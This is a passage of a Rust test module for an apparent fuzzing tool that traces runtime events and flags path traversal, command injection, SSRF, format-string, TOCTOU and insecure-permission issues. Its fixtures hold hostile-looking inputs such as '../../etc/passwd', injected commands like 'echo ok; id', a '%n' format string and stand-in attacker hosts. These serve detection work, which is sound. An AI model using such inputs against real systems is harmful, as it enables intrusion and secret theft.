    fn the_variables_of_the_runtimes_of_other_languages_are_dropped() {
        for name in [
            "GNAT_FILE_NAME_CASE_SENSITIVE",
            "GFORTRAN_UNBUFFERED_ALL",
            "COB_LIBRARY_PATH",
            "COBPRINTER",
            "ZEND_DONT_UNLOAD_MODULES",
            "USE_ZEND_ALLOC",
        ] {
            assert!(is_internal_env_name(name), "{name}");
        }
        for name in [
            "GNATS_URL",
            "COBALT_HOME",
            "ACME_COB_HOME",
            "ZENDESK_URL",
            "PHP_ENV",
        ] {
            assert!(!is_internal_env_name(name), "{name}");
        }
    }

    #[test]
    fn sanitizer_symbolizer_file_probes_are_dropped() {
        // llvm-symbolizer's own debuginfod cache miss is not the target's
        // missing file — it must not become a missing-dependency row.
        let log = concat!(
            "{\"e\":\"open\",\"p\":\"/home/u/.cache/llvm-debuginfod/x\",\"r\":-1,\"n\":2}\n",
            "{\"e\":\"open\",\"p\":\"/etc/app.conf\",\"r\":-1,\"n\":2}\n",
        );
        let evs = parse_str(log);
        assert_eq!(
            evs,
            vec![RuntraceEvent::FileMissing {
                syscall: "open".to_owned(),
                path: "/etc/app.conf".to_owned(),
                taint_offset: None,
            }]
        );
    }

    #[test]
    fn internal_bhf_getenv_events_are_dropped() {
        let log = concat!(
            "{\"e\":\"getenv\",\"n\":\"BHF_FAKE_IDENTITY\",\"r\":null}\n",
            "{\"e\":\"getenv\",\"n\":\"ACME_HOME\",\"r\":null}\n",
        );

        let evs = parse_str(log);

        assert_eq!(
            evs,
            vec![RuntraceEvent::EnvVarMissing {
                api: "getenv".to_owned(),
                name: "ACME_HOME".to_owned(),
            }]
        );
    }

    #[test]
    fn parses_open_event() {
        let log = r#"{"e":"open","p":"/etc/missing.conf","r":-1,"n":2}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::FileMissing { syscall, path, .. }
                if syscall == "open" && path == "/etc/missing.conf"
        ));
    }

    /// The shim's `fopen` / `fopen64` hooks log open and missing-file events
    /// under their own names; they are file events like `open`'s.
    #[test]
    fn parses_fopen_events_as_file_events() {
        let log = concat!(
            "{\"e\":\"fopen\",\"p\":\"/etc/widget.cfg\",\"r\":-1,\"n\":2}\n",
            "{\"e\":\"fopen64\",\"p\":\"/var/widget/state\",\"d\":5,\"r\":5}\n",
        );
        let evs = parse_str(log);
        assert_eq!(evs.len(), 2, "{evs:?}");
        assert!(matches!(
            &evs[0],
            RuntraceEvent::FileMissing { syscall, path, .. }
                if syscall == "fopen" && path == "/etc/widget.cfg"
        ));
        assert!(matches!(
            &evs[1],
            RuntraceEvent::FileOpened { syscall, path, fd: 5, .. }
                if syscall == "fopen64" && path == "/var/widget/state"
        ));
    }

    #[test]
    fn parses_tainted_open_records_offset() {
        // `u`=controlled flag, `o`=fuzz-input offset (#422).
        let log = r#"{"e":"open","p":"../../etc/passwd","r":-1,"n":2,"u":1,"o":5}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::FileMissing { syscall, path, taint_offset }
                if syscall == "open" && path == "../../etc/passwd" && *taint_offset == Some(5)
        ));
    }

    #[test]
    fn parses_untainted_open_has_no_offset() {
        // No `u` flag => not controlled, even if an `o` field is present.
        let log = r#"{"e":"open","p":"/etc/hosts","r":-1,"n":2,"o":3}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::FileMissing { taint_offset, .. } if taint_offset.is_none()
        ));
    }

    #[test]
    fn parses_successful_open_and_close_events() {
        let log = concat!(
            "{\"e\":\"open\",\"p\":\"/tmp/acme.conf\",\"d\":7,\"r\":7}\n",
            "{\"e\":\"close\",\"d\":7,\"r\":0}\n",
        );

        let evs = parse_str(log);

        assert_eq!(
            evs,
            vec![
                RuntraceEvent::FileOpened {
                    syscall: "open".to_owned(),
                    fd: 7,
                    path: "/tmp/acme.conf".to_owned(),
                    taint_offset: None,
                },
                RuntraceEvent::FileClosed { fd: 7 },
            ]
        );
    }

    #[test]
    fn parses_unlink_event() {
        let log = r#"{"e":"unlink","p":"../state/session.db","r":0}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::FileDeleted { syscall, path }
                if syscall == "unlink" && path == "../state/session.db"
        ));
    }

    #[test]
    fn parses_insecure_chmod_event() {
        let log = r#"{"e":"insecure_chmod","p":"/tmp/extracted","m":2541}"#; // 0o4755 (setuid)
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::InsecurePermissions { api, path, mode }
                if api == "chmod" && path == "/tmp/extracted" && *mode == 0o4755
        ));
    }

    #[test]
    fn parses_insecure_tempfile_event() {
        let log = r#"{"e":"insecure_tempfile","a":"open","p":"/tmp/scratch.123","f":65}"#; // O_WRONLY|O_CREAT
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::InsecureTempFile { api, path, flags }
                if api == "open" && path == "/tmp/scratch.123" && *flags == 65
        ));
    }

    #[test]
    fn parses_insecure_mkdir_event() {
        let log = r#"{"e":"insecure_mkdir","a":"mkdir","p":"/tmp/shared","m":511}"#; // 0o777
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::InsecurePermissions { api, path, mode }
                if api == "mkdir" && path == "/tmp/shared" && *mode == 0o777
        ));
    }

    #[test]
    fn oracle_hits_from_events_flags_world_writable_mkdir() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::InsecurePermissions {
            api: "mkdir".to_owned(),
            path: "/tmp/shared".to_owned(),
            mode: 0o777,
        }]);
        assert!(
            hits.iter()
                .any(|h| h.rule_id == "BHF-416" && h.api == "mkdir"),
            "world-writable mkdir must flag BHF-416"
        );
    }

    #[test]
    fn parses_path_check_event() {
        let log = r#"{"e":"path_check","a":"access","p":"/var/run/app/state"}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::PathChecked { syscall, path }
                if syscall == "access" && path == "/var/run/app/state"
        ));
    }

    #[test]
    fn parses_connect_event() {
        let log = r#"{"e":"connect","f":1,"a":"/var/run/acme.sock","r":-1,"n":111}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::NetworkUnreachable { family, address }
                if *family == 1 && address == "/var/run/acme.sock"
        ));
    }

    #[test]
    fn parses_dlopen_event() {
        let log = r#"{"e":"dlopen","l":"libfoo.so.4","r":null}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::DlopenFailed { library } if library == "libfoo.so.4"
        ));
    }

    #[test]
    fn parses_system_command_event() {
        let log = r#"{"e":"system","c":"echo ok; id","r":0}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::CommandExecuted { api, command, taint_offset: None }
                if api == "system" && command == "echo ok; id"
        ));
    }

    #[test]
    fn parses_tainted_command_event_offset() {
        // The shim marks a fuzz-controlled command with `u`=1 and `o`=offset.
        let log = r#"{"e":"popen","c":"convert AAAA out.png","u":1,"o":8}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::CommandExecuted { api, taint_offset: Some(8), .. }
                if api == "popen"
        ));
    }

    #[test]
    fn parses_new_taint_sink_events() {
        // Each new shim sink event round-trips into its RuntraceEvent with the
        // byte-origin taint offset, so the SinkTaintTracker can consume it.
        let log = concat!(
            r#"{"e":"exec","a":"execve","p":"/nonexistent/AAAA","u":1,"o":13}"#,
            "\n",
            r#"{"e":"net_egress","a":"getaddrinfo","d":"evil.example","u":1,"o":0}"#,
            "\n",
            r#"{"e":"lib_load","a":"dlopen","l":"/tmp/AAAA.so","u":1,"o":5}"#,
            "\n",
            r#"{"e":"sql","a":"sqlite3_exec","q":"SELECT 'AAAA'","u":1,"o":2}"#,
            "\n",
            r#"{"e":"fs_destroy","a":"unlink","p":"/nonexistent/AAAA","u":1,"o":13}"#,
        );
        let evs = parse_str(log);
        assert_eq!(evs.len(), 5);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::ProcessExec { api, taint_offset: Some(13), .. } if api == "execve"
        ));
        assert!(matches!(
            &evs[1],
            RuntraceEvent::NetworkEgress { api, address, taint_offset: Some(0) }
                if api == "getaddrinfo" && address == "evil.example"
        ));
        assert!(matches!(
            &evs[2],
            RuntraceEvent::LibraryLoad { api, taint_offset: Some(5), .. } if api == "dlopen"
        ));
        assert!(matches!(
            &evs[3],
            RuntraceEvent::SqlQuery { api, taint_offset: Some(2), .. } if api == "sqlite3_exec"
        ));
        assert!(matches!(
            &evs[4],
            RuntraceEvent::DestructiveFsOp { api, taint_offset: Some(13), .. } if api == "unlink"
        ));
    }

    #[test]
    fn parses_controlled_format_string_event() {
        let log = r#"{"e":"format","a":"printf","f":"%x %x %n","u":1}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::FormatString { api, format, controlled }
                if api == "printf" && format == "%x %x %n" && *controlled
        ));
    }

    #[test]
    fn parses_handled_runtime_check_event() {
        let log = r#"{"e":"runtime_check","a":"ada-runtime","l":"ada","x":"Constraint_Error","c":"index_check","h":1,"m":"range check failed","s":"parser.adb:42"}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::RuntimeCheck { api, language, exception, check, handled, message, source }
                if api == "ada-runtime"
                    && language == "ada"
                    && exception == "Constraint_Error"
                    && check == "index_check"
                    && *handled
                    && message == "range check failed"
                    && source == "parser.adb:42"
        ));
    }

    #[test]
    fn parses_native_assertion_failure_event() {
        let log = r#"{"e":"assertion_failed","a":"__assert_fail","x":"len < cap","f":"parser.c","n":42,"g":"parse_frame"}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::RuntimeCheck { api, language, exception, check, handled, message, source }
                if api == "__assert_fail"
                    && language == "c"
                    && exception == "AssertionFailure"
                    && check == "assertion"
                    && !*handled
                    && message == "len < cap"
                    && source == "parser.c:42:parse_frame"
        ));
    }

    #[test]
    fn unknown_event_kind_preserved_as_raw() {
        let log = r#"{"e":"future_event","x":1}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(&evs[0], RuntraceEvent::Unknown { .. }));
    }

    #[test]
    fn empty_and_garbage_lines_handled() {
        let log = "\n\nnot json at all\n{\"e\":\"open\",\"p\":\"/x\",\"r\":-1,\"n\":2}\n";
        let evs = parse_str(log);
        assert_eq!(evs.len(), 2);
        assert!(matches!(&evs[0], RuntraceEvent::Unknown { .. }));
        assert!(matches!(&evs[1], RuntraceEvent::FileMissing { .. }));
    }

    #[test]
    fn dedupe_in_place_keeps_first_occurrence_order() {
        let mut evs = vec![
            RuntraceEvent::EnvVarMissing {
                api: "getenv".to_owned(),
                name: "ACME".to_owned(),
            },
            RuntraceEvent::FileMissing {
                syscall: "open".to_owned(),
                path: "/etc/acme.conf".to_owned(),
                taint_offset: None,
            },
            RuntraceEvent::EnvVarMissing {
                api: "getenv".to_owned(),
                name: "ACME".to_owned(),
            },
        ];

        dedupe_in_place(&mut evs);

        assert_eq!(
            evs,
            vec![
                RuntraceEvent::EnvVarMissing {
                    api: "getenv".to_owned(),
                    name: "ACME".to_owned(),
                },
                RuntraceEvent::FileMissing {
                    syscall: "open".to_owned(),
                    path: "/etc/acme.conf".to_owned(),
                    taint_offset: None,
                },
            ]
        );
    }

    /// A log with more events than the limit is read up to it, and a file still
    /// open there is no leak. The comparisons between the events do not count.
    #[test]
    fn a_log_over_the_limit_is_read_up_to_it() {
        let open = "{\"e\":\"open\",\"p\":\"/srv/a\",\"r\":3,\"n\":0,\"d\":3}\n";
        let close = "{\"e\":\"close\",\"d\":3,\"r\":0}\n";
        let compared = "{\"e\":\"cmplog\",\"k\":\"memcmp\",\"a\":\"41\",\"b\":\"42\"}\n";
        let log = [&compared.repeat(100), open, close, compared, open, close].concat();
        let size = 2 * (open.len() + close.len());

        let (all, whole) = read_events(log.as_bytes(), size);
        assert!(whole);
        assert_eq!(all, parse_str(&[open, close, open, close].concat()));

        let (some, whole) = read_events(log.as_bytes(), size - 1);
        assert!(!whole);
        assert_eq!(some[..3], all[..3]);
        assert_eq!(some[3..], [RuntraceEvent::LogCut]);
        assert_eq!(oracle_hits_from_events(&some), []);
    }

    /// Files used one after another get the same descriptor, so the `close` of
    /// the second is a repeated event, and the second is no leak for that.
    #[test]
    fn dedupe_in_place_keeps_the_close_of_every_open() {
        let open = |path: &str| RuntraceEvent::FileOpened {
            syscall: "open".to_owned(),
            fd: 3,
            path: path.to_owned(),
            taint_offset: None,
        };
        let close = || RuntraceEvent::FileClosed { fd: 3 };
        let used = vec![open("/srv/a.conf"), close(), open("/srv/b.conf"), close()];

        let mut events = [used.clone(), used.clone()].concat();
        dedupe_in_place(&mut events);
        assert_eq!(events, used, "what repeats as a whole is dropped");
        assert_eq!(oracle_hits_from_events(&events), []);

        events.extend([open("/srv/leaked.conf"), open("/srv/c.conf"), close()]);
        dedupe_in_place(&mut events);
        let hits = oracle_hits_from_events(&events);
        let leaks: Vec<_> = hits.iter().map(|hit| hit.evidence_value("path")).collect();
        assert_eq!(leaks, [Some("/srv/leaked.conf")]);
    }

    #[test]
    fn oracle_hits_from_events_maps_parent_path_file_events() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::FileMissing {
            syscall: "open".to_owned(),
            path: "../secrets/token.txt".to_owned(),
            taint_offset: None,
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "path-traversal-ada");
        assert_eq!(hits[0].rule_id, "BHF-101");
        assert_eq!(hits[0].api, "open");
        assert_eq!(hits[0].evidence_value("path"), Some("../secrets/token.txt"));
    }

    #[test]
    fn raw_tainted_open_does_not_emit_bhf405_per_input() {
        // BHF-405 is confirmed only by cross-execution correlation, never
        // by a single raw open event — so the per-input oracle pass must
        // not emit it (that is what prevents a per-input flood).
        let hits = oracle_hits_from_events(&[RuntraceEvent::FileMissing {
            syscall: "open".to_owned(),
            path: "config/../../etc/passwd".to_owned(),
            taint_offset: Some(0),
        }]);
        assert!(
            !hits.iter().any(|h| h.rule_id == "BHF-405"),
            "BHF-405 must not be emitted from the per-input oracle pass"
        );
    }

    #[test]
    fn sink_tracker_confirms_consistently_tainted_open_path() {
        // A path tainted on every execution that opens it (and never
        // untainted) is a genuine fuzz-controlled open → BHF-405.
        let mut tracker = SinkTaintTracker::default();
        tracker.observe(
            &[RuntraceEvent::FileMissing {
                syscall: "open".to_owned(),
                path: "../../etc/passwd".to_owned(),
                taint_offset: Some(4),
            }],
            b"GET ../../etc/passwd",
        );

        let confirmed = tracker.confirmed();
        assert_eq!(confirmed.len(), 1);
        assert_eq!(confirmed[0].class, SinkClass::OpenPath);
        assert_eq!(confirmed[0].subject, "../../etc/passwd");
        assert_eq!(confirmed[0].taint_offset, 4);
        assert_eq!(confirmed[0].input, b"GET ../../etc/passwd");

        let hits = confirmed_sink_hits(&confirmed[0]);
        let [hit] = hits.as_slice() else {
            panic!("confirmed open yields BHF-405 alone: {hits:?}");
        };
        assert_eq!(hit.rule_id, "BHF-405");
        assert_eq!(hit.oracle_name, "path-controlled-open-runtime");
        assert_eq!(hit.evidence_value("path"), Some("../../etc/passwd"));
        assert!(
            hit.evidence_value("taint_path")
                .is_some_and(|p| p.contains("→ open(path)")),
            "BHF-405 hit must carry a source→sink taint path"
        );
    }

    /// A target that looks for a file before it opens it has used no constant
    /// with that, and a lookup alone opens nothing.
    #[test]
    fn a_lookup_of_a_path_from_the_input_neither_hides_its_open_nor_counts_as_one() {
        let confirmed = |lines: &[&str]| -> Vec<String> {
            let mut tracker = SinkTaintTracker::default();
            tracker.observe(&parse_str(&lines.join("\n")), b"/srv/from-input");
            let confirmed = tracker.into_confirmed().into_iter();
            confirmed.map(|sink| sink.api).collect()
        };
        let open = r#"{"e":"open","p":"/srv/from-input","d":3,"r":3,"u":1,"o":0}"#;
        for lookup in ["stat", "access", "faccessat", "readlink", "readlinkat"] {
            let of_a_constant = format!(r#"{{"e":"{lookup}","p":"/srv/from-input","r":-1,"n":2}}"#);
            let of_the_input = of_a_constant.replace("}", r#","u":1,"o":0}"#);
            assert_eq!(confirmed(&[&of_the_input, open]), ["open"], "{lookup}");
            assert!(confirmed(&[&of_the_input]).is_empty(), "{lookup} alone");
            assert!(confirmed(&[&of_a_constant, open]).is_empty(), "{lookup}");
        }
    }

    #[test]
    fn sink_tracker_suppresses_path_also_seen_untainted() {
        // A program constant the auto-dictionary echoes into one input
        // (tainted there) but that is opened on other inputs WITHOUT being
        // present (untainted) must NOT be confirmed — this is the 0-FP
        // guarantee for a sanitized/fixed-path open.
        let mut tracker = SinkTaintTracker::default();
        // Execution 1: the constant happened to appear in the input.
        tracker.observe(
            &[RuntraceEvent::FileMissing {
                syscall: "open".to_owned(),
                path: "/etc/app.conf".to_owned(),
                taint_offset: Some(7),
            }],
            b"junk...../etc/app.conf",
        );
        // Execution 2: same constant opened, but not derived from the input.
        tracker.observe(
            &[RuntraceEvent::FileMissing {
                syscall: "open".to_owned(),
                path: "/etc/app.conf".to_owned(),
                taint_offset: None,
            }],
            b"unrelated input",
        );
        assert!(
            tracker.confirmed().is_empty(),
            "a path also opened untainted must be suppressed (program constant)"
        );
        // Whichever of the two it was seen as first.
        let mut untainted_first = SinkTaintTracker::default();
        for taint_offset in [None, Some(7)] {
            untainted_first.observe(
                &[RuntraceEvent::FileMissing {
                    syscall: "open".to_owned(),
                    path: "/etc/app.conf".to_owned(),
                    taint_offset,
                }],
                b"junk...../etc/app.conf",
            );
        }
        assert!(untainted_first.confirmed().is_empty());
    }

    #[test]
    fn raw_tainted_command_does_not_emit_bhf431_per_input() {
        // BHF-431 is confirmed only by cross-execution correlation, never by a
        // single raw command event — the per-input oracle pass must not emit it
        // (that is what prevents a per-input flood and keeps it taint-gated).
        let hits = oracle_hits_from_events(&[RuntraceEvent::CommandExecuted {
            api: "system".to_owned(),
            command: "convert AAAA out.png".to_owned(),
            taint_offset: Some(8),
        }]);
        assert!(
            !hits.iter().any(|h| h.rule_id == "BHF-431"),
            "BHF-431 must not be emitted from the per-input oracle pass"
        );
    }

    #[test]
    fn sink_tracker_confirms_consistently_tainted_command() {
        // A command tainted on every execution that runs it (and never
        // untainted) is a genuine fuzz-controlled shell exec → BHF-431.
        let mut tracker = SinkTaintTracker::default();
        tracker.observe(
            &[RuntraceEvent::CommandExecuted {
                api: "system".to_owned(),
                command: "convert /tmp/AAAA out.png".to_owned(),
                taint_offset: Some(5),
            }],
            b"AAAA",
        );

        let confirmed = tracker.confirmed();
        assert_eq!(confirmed.len(), 1);
        assert_eq!(confirmed[0].class, SinkClass::ProcessExec);
        assert_eq!(confirmed[0].subject, "convert /tmp/AAAA out.png");
        assert_eq!(confirmed[0].taint_offset, 5);
        assert_eq!(confirmed[0].input, b"AAAA");

        let hits = confirmed_sink_hits(&confirmed[0]);
        // No shell syntax in it, so no BHF-304 beside it.
        let [hit] = hits.as_slice() else {
            panic!("confirmed command yields BHF-431 alone: {hits:?}");
        };
        assert_eq!(hit.rule_id, "BHF-431");
        assert_eq!(hit.oracle_name, "command-controlled-runtime");
        assert_eq!(hit.api, "system");
        assert!(
            hit.evidence_value("taint_path")
                .is_some_and(|p| p.contains("→ system(command)")),
            "BHF-431 hit must carry a source→sink taint path"
        );
    }

    #[test]
    fn sink_tracker_suppresses_command_also_seen_untainted() {
        // A hardcoded command the auto-dictionary echoes into one input
        // (tainted there) but that also runs on other inputs WITHOUT being
        // present (untainted) must NOT be confirmed — the 0-FP guarantee for a
        // constant command that merely contains shell metacharacters.
        let mut tracker = SinkTaintTracker::default();
        tracker.observe(
            &[RuntraceEvent::CommandExecuted {
                api: "system".to_owned(),
                command: "git status".to_owned(),
                taint_offset: Some(3),
            }],
            b"xxxgit status",
        );
        tracker.observe(
            &[RuntraceEvent::CommandExecuted {
                api: "system".to_owned(),
                command: "git status".to_owned(),
                taint_offset: None,
            }],
            b"unrelated input",
        );
        assert!(
            tracker.confirmed().is_empty(),
            "a command also run untainted must be suppressed (program constant)"
        );
    }

    #[test]
    fn sink_tracker_confirms_every_new_sink_class() {
        // Each new taint sink class, tainted-and-never-untainted, confirms its
        // oracle with a source→sink taint path. Exec/network/library/sql/
        // destructive-fs cover the full breadth of the sink-oracle subsystem.
        let cases: &[(RuntraceEvent, SinkClass, &str, &str, &str)] = &[
            (
                RuntraceEvent::ProcessExec {
                    api: "execve".to_owned(),
                    program: "/tmp/AAAA/payload".to_owned(),
                    taint_offset: Some(0),
                },
                SinkClass::ProcessExec,
                "BHF-431",
                "command-controlled-runtime",
                "→ execve(command)",
            ),
            (
                RuntraceEvent::NetworkEgress {
                    api: "getaddrinfo".to_owned(),
                    address: "attacker.example".to_owned(),
                    taint_offset: Some(2),
                },
                SinkClass::NetworkEgress,
                "BHF-433",
                "ssrf-controlled-runtime",
                "→ getaddrinfo(address)",
            ),
            (
                RuntraceEvent::LibraryLoad {
                    api: "dlopen".to_owned(),
                    library: "/tmp/AAAA/evil.so".to_owned(),
                    taint_offset: Some(1),
                },
                SinkClass::LibraryLoad,
                "BHF-435",
                "library-load-controlled-runtime",
                "→ dlopen(path)",
            ),
            (
                RuntraceEvent::SqlQuery {
                    api: "sqlite3_exec".to_owned(),
                    query: "SELECT * FROM t WHERE x='AAAA'".to_owned(),
                    taint_offset: Some(3),
                },
                SinkClass::SqlQuery,
                "BHF-441",
                "sql-injection-runtime",
                "→ sqlite3_exec(sql)",
            ),
            (
                RuntraceEvent::DestructiveFsOp {
                    api: "unlink".to_owned(),
                    path: "/tmp/AAAA".to_owned(),
                    taint_offset: Some(0),
                },
                SinkClass::DestructivePath,
                "BHF-440",
                "destructive-path-controlled-runtime",
                "→ unlink(path)",
            ),
        ];
        for (event, class, rule, oracle, taint_needle) in cases {
            let mut tracker = SinkTaintTracker::default();
            tracker.observe(std::slice::from_ref(event), b"AAAA");
            let confirmed = tracker.confirmed();
            assert_eq!(confirmed.len(), 1, "{rule}: one confirmed sink");
            assert_eq!(confirmed[0].class, *class, "{rule}: class");
            let hits = confirmed_sink_hits(&confirmed[0]);
            let [hit] = hits.as_slice() else {
                panic!("{rule}: confirmed sink must yield one hit: {hits:?}");
            };
            assert_eq!(hit.rule_id, *rule);
            assert_eq!(hit.oracle_name, *oracle);
            assert_eq!(hit.evidence_value("controlled"), Some("true"));
            assert!(
                hit.evidence_value("taint_path")
                    .is_some_and(|p| p.contains(taint_needle)),
                "{rule}: taint_path must contain {taint_needle:?}"
            );
        }
    }

    #[test]
    fn sink_tracker_suppresses_every_class_when_also_untainted() {
        // The never-untainted 0-FP guarantee holds uniformly across classes: a
        // constant destination/library/query reached without taint on any
        // execution is never confirmed, even if echoed into one input.
        let tainted_then_clean = |tainted: RuntraceEvent, clean: RuntraceEvent| {
            let mut tracker = SinkTaintTracker::default();
            tracker.observe(&[tainted], b"echoed-constant-xyz");
            tracker.observe(&[clean], b"unrelated");
            tracker.confirmed().is_empty()
        };
        assert!(tainted_then_clean(
            RuntraceEvent::NetworkEgress {
                api: "getaddrinfo".to_owned(),
                address: "metrics.internal".to_owned(),
                taint_offset: Some(1),
            },
            RuntraceEvent::NetworkEgress {
                api: "getaddrinfo".to_owned(),
                address: "metrics.internal".to_owned(),
                taint_offset: None,
            },
        ));
        assert!(tainted_then_clean(
            RuntraceEvent::SqlQuery {
                api: "PQexec".to_owned(),
                query: "SELECT version()".to_owned(),
                taint_offset: Some(0),
            },
            RuntraceEvent::SqlQuery {
                api: "PQexec".to_owned(),
                query: "SELECT version()".to_owned(),
                taint_offset: None,
            },
        ));
    }

    #[test]
    fn oracle_hits_from_events_correlates_toctou_check_then_open() {
        // access(P) then open(P) on the same path is a TOCTOU race.
        let hits = oracle_hits_from_events(&[
            RuntraceEvent::PathChecked {
                syscall: "access".to_owned(),
                path: "/var/run/app/state".to_owned(),
            },
            RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 5,
                path: "/var/run/app/state".to_owned(),
                taint_offset: None,
            },
        ]);
        let toctou: Vec<_> = hits.iter().filter(|h| h.rule_id == "BHF-418").collect();
        assert_eq!(toctou.len(), 1, "exactly one TOCTOU hit");
        assert_eq!(toctou[0].api, "access->open");
        assert_eq!(toctou[0].evidence_value("path"), Some("/var/run/app/state"));
    }

    #[test]
    fn oracle_hits_from_events_ignores_check_and_open_of_different_paths() {
        let hits = oracle_hits_from_events(&[
            RuntraceEvent::PathChecked {
                syscall: "access".to_owned(),
                path: "/var/run/app/a".to_owned(),
            },
            RuntraceEvent::FileOpened {
                syscall: "open".to_owned(),
                fd: 5,
                path: "/var/run/app/b".to_owned(),
                taint_offset: None,
            },
        ]);
        assert!(
            !hits.iter().any(|h| h.rule_id == "BHF-418"),
            "different paths must not correlate as TOCTOU"
        );
    }

    #[test]
    fn oracle_hits_from_events_maps_network_egress_events() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::NetworkUnreachable {
            family: 2,
            address: "metadata.google.internal:80".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "ssrf-ada");
        assert_eq!(hits[0].rule_id, "BHF-303");
        assert_eq!(hits[0].api, "connect");
        assert_eq!(
            hits[0].evidence_value("address"),
            Some("metadata.google.internal:80")
        );
    }

    #[test]
    fn oracle_hits_from_events_maps_sensitive_env_access() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::EnvVarMissing {
            api: "getenv".to_owned(),
            name: "DB_PASSWORD".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "sensitive-env-ada");
        assert_eq!(hits[0].rule_id, "BHF-305");
        assert_eq!(hits[0].api, "getenv");
        assert_eq!(hits[0].evidence_value("env_var"), Some("DB_PASSWORD"));
    }

    #[test]
    fn oracle_hits_from_events_preserves_secure_env_api() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::EnvVarMissing {
            api: "secure_getenv".to_owned(),
            name: "DB_PASSWORD".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "sensitive-env-ada");
        assert_eq!(hits[0].rule_id, "BHF-305");
        assert_eq!(hits[0].api, "secure_getenv");
        assert_eq!(hits[0].evidence_value("env_var"), Some("DB_PASSWORD"));
    }

    #[test]
    fn oracle_hits_from_events_maps_present_sensitive_env_access() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::EnvVarAccess {
            api: "getenv".to_owned(),
            name: "AWS_SECRET_ACCESS_KEY".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "sensitive-env-ada");
        assert_eq!(hits[0].rule_id, "BHF-305");
        assert_eq!(hits[0].api, "getenv");
        assert_eq!(
            hits[0].evidence_value("env_var"),
            Some("AWS_SECRET_ACCESS_KEY")
        );
    }

    #[test]
    fn oracle_hits_from_events_ignores_ordinary_env_access() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::EnvVarMissing {
            api: "getenv".to_owned(),
            name: "ACME_CONFIG_DIR".to_owned(),
        }]);

        assert!(hits.is_empty());
    }

    #[test]
    fn oracle_hits_from_events_maps_relative_dlopen_library() {
        let hits = oracle_hits_from_events(&[RuntraceEvent::DlopenFailed {
            library: "plugins/libcodec.so".to_owned(),
        }]);

        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].oracle_name, "dynamic-library-load-runtime");
        assert_eq!(hits[0].rule_id, "BHF-413");
        assert_eq!(hits[0].api, "dlopen");
        assert_eq!(
            hits[0].evidence_value("library"),
            Some("plugins/libcodec.so")
        );
    }

    fn command_event(api: &str, command: &str, taint_offset: Option<u32>) -> RuntraceEvent {
        RuntraceEvent::CommandExecuted {
            api: api.to_owned(),
            command: command.to_owned(),
            taint_offset,
        }
    }

    /// A program constant run through `popen` is not command injection,
    /// whatever shell syntax it holds: no byte of the input is in it, and when
    /// the auto-dictionary echoes it into one input, it still ran without
    /// that input's bytes on every other.
    #[test]
    fn constant_command_with_metacharacters_is_not_bhf304() {
        let constant = "if [ -n \"$HOME\" ]; then case x in x) echo ok;; esac; fi";
        let hits = oracle_hits_from_events(&[command_event("popen", constant, None)]);
        assert!(hits.is_empty(), "{hits:?}");

        let mut tracker = SinkTaintTracker::default();
        tracker.observe(&[command_event("popen", constant, None)], b"seed");
        // One input carried a run of the constant: that execution's event is
        // tainted, and on its own it is still not a finding.
        let echoed = [command_event("popen", constant, Some(3))];
        assert!(oracle_hits_from_events(&echoed).is_empty());
        tracker.observe(&echoed, b"xx then case");
        let hits: Vec<_> = tracker
            .confirmed()
            .iter()
            .flat_map(confirmed_sink_hits)
            .collect();
        assert!(!hits.iter().any(|hit| hit.rule_id == "BHF-304"), "{hits:?}");
        assert!(hits.is_empty(), "{hits:?}");
        assert_eq!(tracker.constant_shell_commands(), [("popen", constant)]);
    }

    /// A command whose shell syntax comes with the input's bytes, and that
    /// never ran without them, is still BHF-304, from an oracle named for no
    /// language, beside the taint-confirmed BHF-431.
    #[test]
    fn tainted_command_with_metacharacters_still_raises_bhf304() {
        let mut tracker = SinkTaintTracker::default();
        tracker.observe(
            &[command_event(
                "system",
                "echo 'bhf_AAAA; id' > /dev/null",
                Some(0),
            )],
